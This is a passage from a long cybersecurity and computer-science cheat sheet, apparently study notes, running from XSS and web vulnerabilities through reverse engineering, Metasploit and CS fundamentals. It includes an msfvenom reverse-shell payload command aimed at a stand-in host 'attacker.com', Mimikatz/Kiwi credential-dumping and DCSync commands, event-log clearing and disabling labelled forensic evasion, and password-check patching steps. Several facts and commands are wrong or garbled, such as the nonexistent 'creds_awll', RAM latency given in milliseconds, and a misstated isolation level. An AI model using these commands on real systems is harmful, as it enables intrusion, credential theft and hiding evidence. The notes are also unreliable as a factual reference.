2. Reflected (non-persistent): Script in URL, sent to victim
3. DOM-based: Client-side script execution

Example:
Website allows comments: <script>alert('xss')</script>
Comment stored and displayed to other users
Their browsers execute JavaScript

Defense:
- Input validation and sanitization
- Output encoding (encode special characters)
- Content Security Policy (CSP)
- HTTPOnly cookie flag (JS can't access)
```

---

## PART 14: TECHNICAL DEBT & SECURITY CULTURE

### Security Posture Assessment

```
Maturity levels:

Level 1 - Ad hoc:
- No formal processes
- Reactive to incidents
- No budget planning
- Staff wearing many hats

Level 2 - Managed:
- Documented processes
- Defined roles
- Some monitoring
- Annual assessments

Level 3 - Defined:
- Formal framework (NIST, ISO)
- Consistent implementation
- Security by design
- Regular training

Level 4 - Quantitatively managed:
- Metrics-driven
- Continuous improvement
- Security automation
- Risk-based priorities

Level 5 - Optimized:
- Proactive threat hunting
- AI-assisted detection
- Zero trust architecture
- Incident predict/prevent
```

### Security Awareness Culture

```
Building security culture:

✓ Leadership commitment
  - Budget allocation
  - Executive sponsorship
  - Security in strategy

✓ Training & education
  - Annual mandatory training
  - Role-specific training
  - Simulated phishing
  - Incident drills

✓ Communication
  - Security newsletters
  - Awareness posters
  - Email alerts on threats
  - Internal security blog

✓ Accountability
  - Policy enforcement
  - Consequences for violations
  - Rewards for security behavior
  - Transparency in incidents

✓ Continuous improvement
  - Regular assessments
  - Feedback mechanisms
  - Metrics and KPIs
  - Lessons learned process
```

---

## PART 15: VIRTUALIZATION & HARDWARE CONCEPTS

### Enabling Virtualization in BIOS/UEFI

```
Intel Processors:
- Setting: Intel VT-x (Virtualization Technology)
- Location: BIOS → Processor → Virtualization

AMD Processors:
- Setting: SVM (Secure Virtual Machine)
- Location: BIOS → Processor → Virtualization

Steps:
1. Restart computer
2. Enter BIOS (DEL, F2, F10, or F12 during boot)
3. Navigate to CPU/Processor settings
4. Find Virtualization Technology option
5. Enable (turn ON)
6. Save and exit
7. Reboot

Verification (Linux):
grep -E 'vmx|svm' /proc/cpuinfo

Verification (Windows PowerShell):
Get-WmiObject Win32_Processor | Select VirtualizationCapabilities
```

### Virtual Machine Architecture

```
Type 1 Hypervisor (Bare-metal):
- Runs directly on hardware
- Examples: VMware ESXi, Hyper-V, KVM
- Higher performance

Type 2 Hypervisor (Hosted):
- Runs on operating system
- Examples: VirtualBox, VMware Workstation
- More flexibility, lower performance

Virtual machine components:
├─ vCPU: Virtual processor
├─ vRAM: Virtual memory
├─ vDisk: Virtual hard drive
├─ vNIC: Virtual network interface
└─ Snapshot: Point-in-time copy
```

---

## PART 16: WEB VULNERABILITIES & SECURITY

### Common Web Vulnerabilities

| Vulnerability | Description | Impact | Prevention |
|---|---|---|---|
| **Web Cache Deception** | Poisoning web cache with malicious content | Serve malicious content to users | Use cache control headers properly |
| **WebSocket Vulnerabilities** | Weak authentication, unencrypted channels | Intercept, hijack connections | Use WSS (encrypted), proper auth |
| **Prototype Pollution** | Modify object prototypes in JavaScript | Code execution, data theft | Input validation, object freezing |
| **GraphQL API Vulnerabilities** | Query complexity, information disclosure | DoS, data leakage | Query depth limits, authentication |
| **CORS (Cross-Origin Resource Sharing)** | Misconfigured cross-origin access | Unauthorized access, data theft | Restrict CORS origins, use credentials |
| **Path Traversal** | Access files outside intended directory | Read sensitive files | Input validation, canonicalization |
| **Race Conditions** | Timing-dependent logic errors | Data corruption, privilege escalation | Atomic operations, locking |
| **CSRF (Cross-Site Request Forgery)** | Trick user into making unintended request | Unauthorized actions | CSRF tokens, SameSite cookies |
| **Web LLM Attacks** | Prompt injection on web-based LLMs | Data extraction, manipulation | Input validation, system prompt protection |
| **Server-Side Vulnerabilities** | Backend weaknesses | Data breach, code execution | Input validation, least privilege |
| **SQL Injection** | Insert SQL into user input | Database compromise | Parameterized queries, input validation |

---

## PART 17: BLUETOOTH TOOLS & WIRELESS ATTACKS

### Bluetooth Testing Tools

| Tool | Purpose | Protocol |
|------|---------|----------|
| **hciconfig** | Configure Bluetooth adapter | HCI (Host Controller Interface) |
| **hcitool** | Bluetooth device discovery and manipulation | HCI commands |
| **hcidump** | Analyze Bluetooth HCI traffic | Packet inspection |
| **l2ping** | Ping Bluetooth devices | L2CAP protocol |
| **sdptool** | Service Discovery Protocol | Query Bluetooth services |

### WiFi Tools

| Tool | Purpose | Attacks |
|------|---------|---------|
| **iwconfig** | Configure wireless interfaces | Network configuration |
| **iwlist** | Wireless interface information | Scan networks, channels |
| **iw** | Modern nl80211 interface | Modern WiFi configuration |
| **aireplay-ng** | WiFi packet injection and attacks | Deauth, replay, fragmentation |
| **macchanger** | Change MAC address | Spoof hardware identity |

---

## PART 18: TPM (TRUSTED PLATFORM MODULE)

### What Is TPM?

**TPM** is a hardware chip that provides cryptographic functions and secure storage.

```
Functions:
├─ Generate and store cryptographic keys
├─ Measure and verify system integrity
├─ Provide secure authentication
├─ Store passwords and secrets
└─ Enable disk encryption (BitLocker, LUKS)

Benefits:
✓ Hardware-based security (not software)
✓ Isolated from main CPU
✓ Tamper-resistant
✓ Secure boot and attestation
✓ BitLocker/FileVault encryption

Risks if compromised:
✗ Entire system compromised
✗ Encryption keys accessible
✗ Secure boot bypassed
✗ System integrity verification broken

Finding TPM:
- Windows: tpm.msc (TPM Management Console)
- Linux: tpm2-tools, tpm2-abrmd
- Check BIOS for TPM settings
```

---

## PART 19: LOW-LEVEL SYSTEMS & LANGUAGES

### Assembly Language (x86/x64)

```
What is Assembly?
- Lowest-level human-readable code
- Directly maps to CPU instructions
- Different for each processor architecture

Why learn it?
- Understand exploit mechanics
- Reverse engineering binaries
- Optimize critical code
- Security analysis

Common instructions:
mov     # Move data
add     # Add
sub     # Subtract
jmp     # Jump (branch)
call    # Function call
ret     # Return from function
push    # Push to stack
pop     # Pop from stack

Common calling conventions:
- x86 cdecl: Arguments on stack, right-to-left
- x64 System V: Arguments in registers (rdi, rsi, rdx, rcx, r8, r9)
- x64 Windows: Arguments in RCX, RDX, R8, R9

Reading disassembly:
- Identify function prologue (setup)
- Follow data flow (what variables hold)
- Spot security checks (can they be bypassed?)
- Find exploitable conditions
```

### C and C++

```
Memory management:
- Stack: Automatic allocation/deallocation
- Heap: Manual allocation (malloc/new)
- Common pitfall: Use-after-free, double-free

Object lifetime (C++):
- Construction: Initialize object
- Use: Call methods
- Destruction: Cleanup resources
- Common issue: Memory leaks if not cleaned up

COM (Component Object Model):
- Windows API for object-oriented programming
- COM interfaces via virtual function tables (VTables)
- Exploitation: Corrupt VTable pointers
```

### LLVM (Low Level Virtual Machine)

```
What is LLVM?
- Compiler framework and toolchain
- Intermediate representation (IR)
- Used by: Clang, Swift, Rust, many others

IR (Intermediate Representation):
- Machine-independent code format
- Between source code and machine code
- Allows optimization passes
- Can be analyzed for vulnerabilities

Why it matters:
- Optimization passes can introduce bugs
- IR analysis detects security issues
- Compiler exploits possible (rare)
- Obfuscation via IR transformations
```

### Compilation & Decompilation

```
Compilation process:
1. Source code (C, C++, etc.)
2. Lexing: Break into tokens
3. Parsing: Build abstract syntax tree (AST)
4. Semantic analysis: Type checking, scope
5. Intermediate representation: LLVM IR
6. Optimization passes: Remove inefficiencies
7. Code generation: Machine code
8. Linking: Combine object files
9. Executable/library

Decompilation/Disassembly:
- Reverse process
- Tools: Ghidra, IDA Pro, Binary Ninja
- Recover original source intent
- Not always perfect (optimizations lose information)

Patching binaries:
- Modify executable directly
- Change instructions
- Bypass checks
- Requires understanding assembly
```

---

## PART 20: OFFENSIVE TOOLING & EXPLOIT DEVELOPMENT

### Assembly-Level Exploit Concepts

```
Stack-based exploitation:
- Buffer overflow into stack
- Overwrite return address
- Jump to shellcode or ROP gadgets
- Execution of attacker code

Heap-based exploitation:
- Overflow heap allocations
- Corrupt metadata/pointers
- Trigger code execution
- More complex than stack

ROP (Return-Oriented Programming):
- String together existing code gadgets
- Each gadget ends with RET
- Bypass NX/DEP (code in data segment)
- Gadget chains = Turing complete
- Example: gadget1 (set arg1); gadget2 (set arg2); gadget3 (call function)

Control flow hijacking:
- Overwrite function pointers
- Overwrite return address
- Overwrite object VTable (C++)
- Trigger unintended code path
```

### Translating C/C++ to Assembly

```
Example: Simple function

C code:
int add(int a, int b) {
    return a + b;
}

x64 System V Assembly:
add:
    mov eax, edi        # First arg (a) in edi, move to eax
    add eax, esi        # Second arg (b) in esi, add to eax
    ret                 # Return (result in eax)

Key insights:
- Arguments in specific registers
- Return value in eax/rax
- Stack used for local variables
- Prologue/epilogue for function setup/cleanup
```

---

## PART 21: DEFENSIVE TOOLING & OPERATIONS

### SIEM/EDR Basics

```
SIEM (Security Information and Event Management):
Purpose:
- Centralize log collection
- Correlate events across systems
- Detect security incidents
- Generate alerts
- Create reports

Components:
1. Agents: Collect logs from systems
2. Parsers: Normalize log formats
3. Storage: Database for logs
4. Analysis: Pattern matching, ML
5. Alerting: Notify on suspicion
6. Dashboard: Visualization

Common SIEMs:
- Splunk: Powerful, expensive
- ELK Stack: Open source, free
- Graylog: Good visualization
- ArcSight: Enterprise

Setting up SIEM:
1. Identify log sources (servers, firewalls, endpoints)
2. Configure log forwarding to SIEM
3. Define parsing rules (normalize formats)
4. Create correlation rules (detect attacks)
5. Set up alerting (notify security team)
6. Dashboard for monitoring
7. Regular tuning (reduce false positives)
```

### EDR (Endpoint Detection & Response)

```
Purpose:
- Monitor endpoint (user computer) activity
- Detect malicious behavior
- Respond to threats (isolate, kill process)
- Provide forensics after incident

Monitoring:
- Process execution
- Network connections
- File modifications
- Registry changes (Windows)
- Memory access
- API calls

Detection methods:
- Signature-based (known malware)
- Behavior-based (suspicious actions)
- Machine learning (anomalies)
- Rules (specific patterns)

Common EDRs:
- CrowdStrike Falcon
- Microsoft Defender for Endpoint
- Endpoint Sensory and Response (ESR)
- Bit9 + Carbon Black
```

### Firewalls & Network Defenses

```
How firewalls work:
1. Packet arrives
2. Firewall inspects:
   - Source/destination IP
   - Source/destination port
   - Protocol
   - Connection state
3. Match against rules
4. Action: ACCEPT, DROP, REJECT

Stateful inspection:
- Track connection state
- Know if packet is reply to outbound connection
- More intelligent than stateless

DPI (Deep Packet Inspection):
- Examine packet content
- Detect malware, exploits
- Can be bypassed (encryption)

Next-Generation Firewall (NGFW):
- DPI + application awareness
- HTTP/HTTPS inspection
- Advanced threat protection
- Can detect encrypted malware (harder)

IDS/IPS (Intrusion Detection/Prevention):
- Network-based anomaly detection
- Alert on suspicious traffic
- Block malicious traffic (IPS)
```

---

## PART 22: MALWARE ANALYSIS & REVERSE ENGINEERING

### Dynamic Analysis Tools

| Tool | OS | Purpose |
|------|-----|---------|
| **x32dbg** | Windows | Debug 32-bit applications |
| **x64dbg** | Windows | Debug 64-bit applications |
| **GDB** | Linux | GNU Debugger |
| **Frida** | Any | Dynamic instrumentation |
| **WinDbg** | Windows | Advanced kernel debugging |

### Static Analysis Tools

| Tool | Purpose | Analysis |
|------|---------|----------|
| **Ghidra** | Disassembly/decompilation | Free NSA tool |
| **IDA Pro** | Industry standard | Very powerful, expensive |
| **Binary Ninja** | Modern disassembler | Good UI, cloud features |
| **dnSpy** | .NET decompiler | Reverse C# apps |
| **dotPeek** | .NET decompiler | JetBrains tool |
| **Cutter** | GUI for Radare2 | User-friendly |

### Malware Analysis Techniques

#### Debugger Tricks (x32dbg/x64dbg)

```
Changing process names:
- Malware checks debugger presence by process name
- x32dbg.exe → x96dbg.exe (rename executable)
- Tricks malware into thinking not debugged

Bypassing password screens:
- Find password verification code
- Set breakpoint after check
- Modify flags/registers to indicate success
- Continue execution
- Password bypassed

Process manipulation:
- Modify variables during execution
- Change return values
- Skip functions entirely
- Jump to arbitrary code
- All while running!
```

#### APK Unpacking (Android)

```
APK structure:
- Android Package file
- Actually a ZIP archive
- Contains:
  ├─ AndroidManifest.xml
  ├─ resources.arsc
  ├─ classes.dex (compiled Java)
  ├─ lib/ (native libraries)
  └─ assets/ (game/app files)

Unpacking:
1. Rename .apk to .zip
2. Unzip to folder
3. Contents accessible
4. Modify if needed
5. Repackage as APK
6. Sign with key
7. Reinstall

DEX decompilation:
- classes.dex contains Java bytecode
- Tools: apktool, jadx
- Recover original Java code
- Analyze logic
```

#### JAR/WAR Unpacking

```
JAR (Java Archive):
- ZIP file containing compiled Java
- classes/ folder with .class files
- lib/ for dependencies
- META-INF/ for metadata

Unpacking:
jar xf myapp.jar

Decompilation:
- CFR, Fernflower, Procyon
- Converts bytecode back to Java source
- Recover original logic
```

#### Bypassing Password Screens

```
Techniques:
1. Debugger patching
   - Break at password check
   - Modify registers to indicate success
   
2. Direct patch
   - Find bytes for "jne wrong_password"
   - Replace with "jmp correct_password"
   
3. Memory modification
   - Unlock flag in memory
   - Bypass cryptographic check
   
4. DLL injection
   - Load custom DLL before check
   - Hook password function
   - Return success

Tools:
- x32dbg/x64dbg for debugging
- Hex editor for static patching
- OllyDbg (older, still used)
```

---

## PART 23: RECONNAISSANCE & INFORMATION GATHERING

### Advanced Reconnaissance Commands

```bash
# System identification
cat /etc/*release           # OS version
uname -a                    # Kernel info
lscpu                       # CPU details
lshw                        # Full hardware inventory

# User enumeration
groups                      # User groups
who, w                      # Logged in users
lastlog                     # Last login records
net user (Windows)          # User accounts
net localgroup administrators  # Admin members

# Network reconnaissance
ifconfig, ip addr          # Network config
netstat -rn               # Routing table
arp -a                    # ARP cache
cat /etc/networks         # Network mappings

# Service enumeration
netstat -tulpn            # Listening services
ps auxww                  # Running processes
service --status-all      # Service status

# Web reconnaissance
robots.txt                # Disallowed paths
sitemap.xml              # Site structure
view-source              # View HTML source
inspect element          # Browser dev tools
MX lookup                # Mail server records
Bounced emails           # Misconfigured servers

# Domain information
whois domain.com         # Registrant info
dnsrecon -d domain.com   # DNS records
dnsenum domain.com       # Subdomain enumeration
nslookup domain.com      # DNS lookup
dig domain.com           # DNS detailed info
host domain.com          # Hostname lookup

# Subdomain/host discovery
sublist3r -d domain.com  # Subdomain finder
wafw00f domain.com       # WAF detection
FQDN lookup              # Fully qualified domain name

# Network scanning
nmap target              # Port scanning
netdiscover -r 10.0.0.0/8  # ARP scan
dirb http://target       # Directory brute force

# Web security testing
Burp Suite               # Proxy + scanner
curl                     # HTTP requests
Postman                  # API testing
```

### Reconnaissance Methodologies

```
Black Box Testing:
- No internal knowledge
- Simulate external attacker
- Only public information
- Most realistic threat

Grey Box Testing:
- Some internal knowledge
- Partial access to systems
- Test from inside network
- Realistic insider threat

White Box Testing:
- Full access to source code
- Complete system knowledge
- Most thorough testing
- Verify code security
```

---

## PART 24: ADVANCED LINUX & WINDOWS COMMANDS

### Important Linux Concepts

```
Terminals vs Pseudoterminals (PTY):
- Terminal: Physical hardware (old)
- PTY: Software emulation (modern)
- SSH uses PTY for interactive shell
- Non-interactive (cron, init.d) use pipes

Shell Types:
- bash: Bourne Again Shell (default Linux)
- sh: POSIX shell
- dash: Debian Almquist Shell (faster)
- ash: Restricted shell
- tcsh: Enhanced csh
- zsh: Zsh (very powerful)
- ksh: Korn shell

Check current shell:
echo $SHELL
cat /etc/passwd | grep username | cut -d: -f7
```

### Kernel Types

```
Five kernel architectures:

1. Monolithic kernel:
   - Everything in kernel space
   - Fast, but large
   - Example: Linux, Unix
   - Problem: One bug = system crash

2. Microkernel:
   - Only essential in kernel space
   - Everything else as services
   - Example: Minix, QNX
   - Advantage: More reliable

3. Hybrid kernel:
   - Combine monolithic + microkernel
   - Example: Windows NT, macOS
   - Performance + Reliability

4. Exokernel:
   - Library OS approach
   - Minimum abstractions
   - Example: MIT Exokernel
   - High performance, complex

5. Nanokernel:
   - Extremely minimal
   - Almost everything outside kernel
   - Very small kernel (kilobytes)
   - Rare in practice
```

### Command Help Resources

```bash
# Get help
man command             # Manual page (comprehensive)
whatis command          # One-line description
apropos keyword         # Find commands by keyword
command --help          # Built-in help
info command            # Info pages (GNU)
tldr command            # Simplified man (if installed)

# Examples
man ls                  # View ls manual
apropos "list files"    # Find list-related commands
which ls                # Find command location
```

### Useful Linux Utilities

```bash
# File manipulation
base64 -d file          # Decode base64
tr 'a-z' 'A-Z'         # Translate characters
sort file               # Sort lines
uniq file              # Remove duplicates
wc -l file             # Count lines

# Output redirection
>                      # Redirect stdout (overwrite)
>>                     # Append stdout
<                      # Redirect stdin
2>&1                   # Redirect stderr to stdout
EOF                    # Here document (multi-line input)

# Text processing
sed 's/old/new/'       # Stream editor (find/replace)
awk '{print $1}'       # Text processing language
grep pattern           # Find text
cut -d: -f1            # Cut fields

# Process control
kill PID               # Terminate process
jobs                   # Background jobs
fg %1                  # Bring to foreground
bg %1                  # Send to background

# System utilities
timedatectl            # System time settings
cal, ncal              # Calendar display
reboot                 # Restart system
hostname               # System hostname
uptime                 # System uptime
watch -n 1 'command'   # Run command repeatedly

# File operations
chmod +x file          # Make executable
chown user:group file  # Change owner
find / -name pattern   # Search filesystem
ls -d */               # List only directories
touch file{1,2,3}.txt  # Create multiple files
```

### Windows Commands

```bash
# User enumeration
net user                              # List users
net user administrator                # User details
net localgroup                        # List groups
net localgroup administrators         # Admin members
Get-LocalUser | Select Name,LastLogon # PowerShell users

# Service enumeration
tasklist                              # Running processes
tasklist /svc                         # Processes with services
wmic process list brief               # WMI process list
Get-Process                           # PowerShell processes

# Network
netstat -ano                          # Connections with PID
ipconfig /all                         # Network config
arp -a                                # ARP cache
route print                           # Routing table

# Registry (persistence evidence)
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run

# Scheduled tasks
tasklist /svc | find "Schedule"       # Task scheduler
schtasks /query /fo LIST              # List tasks

# Active Directory (domain enumeration)
net user /domain                      # Domain users
net group /domain                     # Domain groups
nltest /dclist:domain.com            # Domain controller listing
```

---

## PART 25: NETWORKING CONCEPTS & DOMAIN CONTROL

### Domain Controller Role

```
What is a Domain Controller?
- Central server managing Windows domain
- Stores user accounts and group policies
- Authenticates users (Kerberos)
- Distributes security policies
- Manages access control

Compromise impact:
- All domain users compromised
- All computers on domain compromised
- Complete network control
- Data accessible
- Lateral movement possible

Network positions (attacking):
1. External: From internet
   └─ Requires VPN or exposed service

2. Perimeter: At network boundary
   └─ DMZ systems, web servers

3. Internal: Inside network
   └─ Most dangerous, full lateral movement

Pivoting:
- Attack → Compromise system A
- Use A to access system B
- Repeat until domain controller
- Each hop = pivot point

Tools:
- Chisel: Tunneling tool
- Proxychains: Proxy chains
- SSH tunnels: Standard Unix method
```

### Network Segmentation

```
Why segment?
- Limit lateral movement
- Isolate sensitive systems
- Contain breaches
- Enforce least privilege

Techniques:
1. VLANs: Virtual network isolation
2. Firewalls: Between segments
3. ACLs: Access control lists
4. Microsegmentation: Per-host isolation
```

---

## PART 26: METASPLOIT & POST-EXPLOITATION FRAMEWORK

### Metasploit Workspace & Session Management

```bash
# Workspace management
workspace -a newworkspace     # Add workspace
workspace -d oldworkspace     # Delete workspace
workspace -l                  # List workspaces
workspace -r oldname newname  # Rename workspace
setg RHOSTS 192.168.1.0/24   # Set global RHOSTS

# Session management
sessions -l                   # List all sessions
sessions -i 1                 # Interact with session 1
sessions -k 1                 # Kill session 1
sessions -u 1                 # Upgrade session to meterpreter
background                    # Background current session

# Payload handling
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=attacker.com LPORT=4444 -f exe > shell.exe
# Generate standalone payload
```

### Credential Management & Kiwi

```bash
# Database of credentials
creds_awll                    # Show all credentials
creds_awll -u username        # Credentials for user
creds_awll -p password        # Credentials with password
creds_awll -t hash            # Credential type (hash, password, token)

# Kiwi (Mimikatz integration in Meterpreter)
load kiwi                     # Load Kiwi module
lsa_dump_sam                  # Dump SAM hashes
lsa_dump_secrets              # LSASS secrets
creds_ssp                     # SSP credentials
creds_msv                     # MSV credentials
dcsync                        # DCSync attack
```

---

## PART 27: WINDOWS EVENT LOG & LOG CLEARING

### Event Log Clearing (Forensic Evasion)

```bash
# Clear Windows event logs
clearev                       # Meterpreter command (clears logs)

# Manual clearing (Windows Command Prompt)
wevtutil cl System            # Clear System log
wevtutil cl Security          # Clear Security log (requires admin)
wevtutil cl Application       # Clear Application log

# PowerShell
Clear-EventLog -LogName System -Confirm:$false
Clear-EventLog -LogName Security -Confirm:$false

# Disable event logging
reg add HKLM\System\CurrentControlSet\Services\EventLog\Security /v Start /t REG_DWORD /d 4

Windows Security Event IDs:
4624: Successful logon
4625: Failed logon
4688: Process creation
4698: Scheduled task created
4720: User account created
4722: User enabled
4765: SID added to user
4768: Kerberos TGT requested
4769: Kerberos service ticket requested

Impact:
✓ Hide attacker activity
✓ Avoid audit trail
✗ Log clearing itself is suspicious (detection)
```

---

## PART 28: DATABASE & SERVICE MANAGEMENT

### PostgreSQL Service Control

```bash
# Start PostgreSQL
/etc/init.d/postgresql start
service postgresql start
systemctl start postgresql      # Modern Linux

# Stop PostgreSQL
/etc/init.d/postgresql stop
service postgresql stop
systemctl stop postgresql

# Connect to PostgreSQL
psql -U username -d database
psql -h localhost -U postgres

# Common queries
\l                            # List databases
\dt                           # List tables
\du                           # List users
CREATE DATABASE name;
CREATE USER name WITH PASSWORD 'pass';
```

---

## PART 29: WIRELESS & REMOTE ACCESS TOOLS

### Cadaver (WebDAV Client)

```bash
# WebDAV file transfer tool
cadaver http://target:port/share

# Interactive commands
ls                            # List files
cd /path                      # Change directory
get file.txt                  # Download file
put file.txt                  # Upload file
mkdir newdir                  # Create directory
```

### Perfmon (Performance Monitor)

```bash
# Windows performance monitoring
perfmon /rel                  # Relative perf data
perfmon /res                  # Open report view
perfmon                       # Full GUI

Use cases:
- Monitor CPU, memory, disk I/O
- Detect malware (high resource usage)
- Performance troubleshooting
```

---

## PART 30: INTERNET ASSIGNED NUMBERS AUTHORITY (IANA)

### IANA & Network Standards

```
IANA responsibilities:
- IP address allocation (regional registries)
- Port number assignment
- Protocol number assignment
- Domain name management
- Autonomous System Numbers (ASNs)

Important port ranges:
0-1023: Well-known ports (system ports)
1024-49151: Registered ports
49152-65535: Dynamic/private ports

Common assignments:
Port 80: HTTP
Port 443: HTTPS
Port 22: SSH
Port 21: FTP
Port 25: SMTP
Port 3306: MySQL
Port 5432: PostgreSQL
```

---

## PART 31: COMPREHENSIVE COMPUTER SCIENCE FUNDAMENTALS

### Data Structures & Algorithms (DSA)

```
Core Data Structures:
- Arrays: Fixed-size, O(1) access
- Linked Lists: Dynamic, O(n) access, O(1) insert
- Stacks: LIFO, function calls, undo
- Queues: FIFO, task scheduling
- Hash Tables: O(1) average lookup
- Trees: Hierarchical, binary search trees
- Graphs: Nodes + edges, networks
- Heaps: Priority ordering, O(log n) operations

Sorting Algorithms:
- QuickSort: O(n log n) average, fast
- MergeSort: O(n log n) guaranteed, stable
- BubbleSort: O(n²), simple
- HeapSort: O(n log n), space efficient
- RadixSort: O(nk), linear for integers

Searching:
- Binary search: O(log n), requires sorted
- Linear search: O(n), works on any list
- Hash table: O(1) average, O(n) worst

Traversal:
- Depth-First Search (DFS): Stack-based
- Breadth-First Search (BFS): Queue-based

Big-O Complexity:
O(1) < O(log n) < O(n) < O(n log n) < O(n²) < O(2^n) < O(n!)
```

### Object-Oriented Programming (OOP)

```
Core Principles:

1. ENCAPSULATION
   └─ Hide internal details, expose interface
   └─ Private variables, public methods

2. INHERITANCE
   └─ Child class inherits from parent
   └─ Code reuse, hierarchies
   └─ Example: Dog extends Animal

3. POLYMORPHISM
   └─ Same interface, different implementations
   └─ Method overriding, overloading
   └─ Different types respond to same call

4. ABSTRACTION
   └─ Hide complexity, expose essentials
   └─ Abstract classes, interfaces
   └─ Example: Vehicle interface for Car, Truck

Design Patterns:
- Singleton: One instance only
- Factory: Create objects
- Observer: Notify on changes
- Decorator: Add behavior
- Strategy: Swap algorithms
```

### Functional Programming (FP)

```
Core Concepts:

1. PURE FUNCTIONS
   └─ Same input = same output
   └─ No side effects
   └─ Easier to test, reason about

2. IMMUTABILITY
   └─ Data cannot change after creation
   └─ Create new data instead of modifying
   └─ Prevents accidental mutation bugs

3. HIGHER-ORDER FUNCTIONS
   └─ Functions taking/returning functions
   └─ map(), filter(), reduce()
   └─ Function composition

4. RECURSION
   └─ Functions calling themselves
   └─ Base case prevents infinite loop
   └─ Elegant for trees, graphs

Map, Filter, Reduce:
- Map: Transform each element
- Filter: Keep matching elements
- Reduce: Combine to single value
```

### Operating Systems (OS)

```
PROCESS:
- Running program instance
- Memory, registers, file handles
- Created: fork() or CreateProcess()
- Terminated: exit() or ExitProcess()

THREAD:
- Lightweight process, shared memory
- Lower context switch overhead
- Easier communication (shared memory)
- Race conditions more likely

CONTEXT SWITCH:
- CPU switches from one process to another
- Save registers to memory
- Load new process registers
- Cost: Cache miss, memory access

USER MODE vs KERNEL MODE:
- User mode: Restricted access, restricted instructions
- Kernel mode: Full hardware access
- System calls: Transition from user to kernel
- Privilege escalation: Exploit to jump to kernel

FILESYSTEMS:
- Ext4: Linux default, journaling
- NTFS: Windows, permissions, compression
- FAT32: Portable, limited features
- APFS: Apple, modern

Scheduling, system calls, context switching all critical for security
```

### Computer Architecture (CA)

```
CPU Components:
- Registers: Fastest storage (bytes)
- ALU: Arithmetic Logic Unit
- Control unit: Fetch/decode/execute
- Cache: Fast memory (L1, L2, L3)

INSTRUCTION CYCLE:
1. Fetch: Get instruction from memory
2. Decode: Interpret instruction
3. Execute: Perform operation
4. Write-back: Store result

MEMORY HIERARCHY:
Registers (ns) → L1 Cache (ns) → L2 Cache → L3 Cache → RAM (ms) → Disk

ASSEMBLY BASICS:
- Registers: eax, ebx, ecx, edx, esi, edi, rax, rbx, etc.
- Instructions: mov, add, sub, jmp, call, ret, push, pop
- Memory addressing: [address], [base + offset]
```

### Memory Management Unit (MMU)

```
VIRTUAL TO PHYSICAL TRANSLATION:
- CPU uses virtual addresses
- MMU translates to physical addresses
- Page tables: Virtual → Physical mapping
- TLB: Cache of recent translations

PAGE TABLES:
- Hierarchical mapping structure
- Each level is a page table entry
- Allows sparse addressing
- Protection bits per page

MEMORY PROTECTION:
- Execute bit: Can run code on page?
- Write bit: Can modify page?
- User bit: User mode accessible?
- Supervisor: Kernel mode only?

VIRTUAL MEMORY:
- Swapping: Disk as extended RAM
- Paging: Fixed 4KB chunks
- Segmentation: Variable size (less common)
- Enables isolation: Process can't read another's memory
```

### Database Management Systems (DBMS)

```
INDEXES:
- Speed up searches
- B-tree: Balanced, general use
- Hash: Fast exact matches
- Trade-off: Memory + slow writes

QUERY PLANNING:
- Optimizer determines execution plan
- Cost estimation for alternatives
- Index usage decision
- Join order optimization

TRANSACTIONS & ACID:
- Atomicity: All or nothing
- Consistency: Valid state before/after
- Isolation: Concurrent don't interfere
- Durability: Persisted after commit

ISOLATION LEVELS:
- Read uncommitted: Dirty reads possible
- Read committed: No dirty reads
- Repeatable read: No phantom reads
- Serializable: Complete isolation
```

### Computer Networks (CN)

```
OSI MODEL (7 LAYERS):
1. Physical: Cables, signals
2. Data Link: Frames, MAC addresses
3. Network: IP addresses, routing
4. Transport: TCP/UDP, ports
5. Session: Connection management
6. Presentation: Encryption, compression
7. Application: HTTP, FTP, DNS

TCP/IP:
- TCP: Reliable, ordered, connection-oriented
- UDP: Unreliable, unordered, connectionless
- IP: Routing, addressing, fragmentation

ROUTING:
- Routing table: Destination → Gateway
- Default gateway: Unknown destinations
- BGP: Internet-scale
- OSPF: Enterprise-scale

SWITCHING & ARP:
- Switch: L2, forwards frames by MAC
- Router: L3, forwards packets by IP
- ARP: Resolve IP → MAC
- VLAN: Virtual network isolation

DNS & SERVICE DISCOVERY:
- A record: IPv4 address
- AAAA: IPv6 address
- MX: Mail server
- CNAME: Alias
- TXT: Text data
```

### Software Engineering (SE)

```
VERSION CONTROL:
- Git: Distributed, modern standard
- SVN: Centralized, older
- Branches: Parallel development
- Commits: Snapshots of code

TESTING:
- Unit: Individual functions
- Integration: Components together
- System: Entire system
- UAT: User acceptance

CI/CD PIPELINES:
- Continuous Integration: Automated builds
- Continuous Delivery: Automated testing
- Continuous Deployment: Automated releases
- Automated workflows

CODE QUALITY:
- Modularity: Small focused units
- DRY: Don't Repeat Yourself
- SOLID: Design principles
- Documentation: Comments
- Maintainability: Easy to modify
```

### Programming Languages (PL)

```
TYPE SYSTEMS:
- Static: Checked at compile-time (Java, C++)
- Dynamic: Checked at runtime (Python, JavaScript)
- Strong: Strict checking
- Weak: Implicit conversion

COMPILATION:
- Compiled: Source → Machine code (C, C++)
- Interpreted: Source → Execution (Python, JavaScript)
- JIT: Just-In-Time compilation (Java, C#)

GARBAGE COLLECTION:
- Automatic memory reclamation
- Reduces manual management
- Reduces memory leaks
- May cause pauses

RUNTIMES:
- JVM: Java Virtual Machine
- CLR: Common Language Runtime (.NET)
- V8: JavaScript engine
- Provide abstraction, enable portability
```

### Compiler Design

```
COMPILATION STAGES:

1. LEXING: Source code → Tokens
2. PARSING: Tokens → Abstract Syntax Tree (AST)
3. SEMANTIC ANALYSIS: Type checking, scope validation
4. INTERMEDIATE REPRESENTATION: High-level, machine-independent code
5. OPTIMIZATION PASSES: Dead code elimination, loop unrolling, inlining
6. CODE GENERATION: IR → Machine code

OPTIMIZATION PASSES:
- Can introduce bugs
- Remove inefficiencies
- Compiler exploits rare but possible
- Obfuscation via IR transformations
```

### Automata Theory

```
FINITE STATE MACHINES (FSM):
- States: Conditions
- Transitions: Rules for state changes
- Alphabet: Input symbols
- Deterministic (DFA) vs Non-deterministic (NFA)

REGULAR EXPRESSIONS:
- Pattern matching
- Kleene star (*): Zero or more
- Plus (+): One or more
- Question (?): Zero or one
- Compiled to DFA

PUSHDOWN AUTOMATA:
- FSM + stack
- Accept context-free languages
- Example: Balanced parentheses
```

### Theory of Computation (TOC)

```
TURING MACHINES:
- Abstract computation model
- Infinite tape, read/write head, states
- Can compute any computable function
- If no algorithm exists, Turing can't solve it

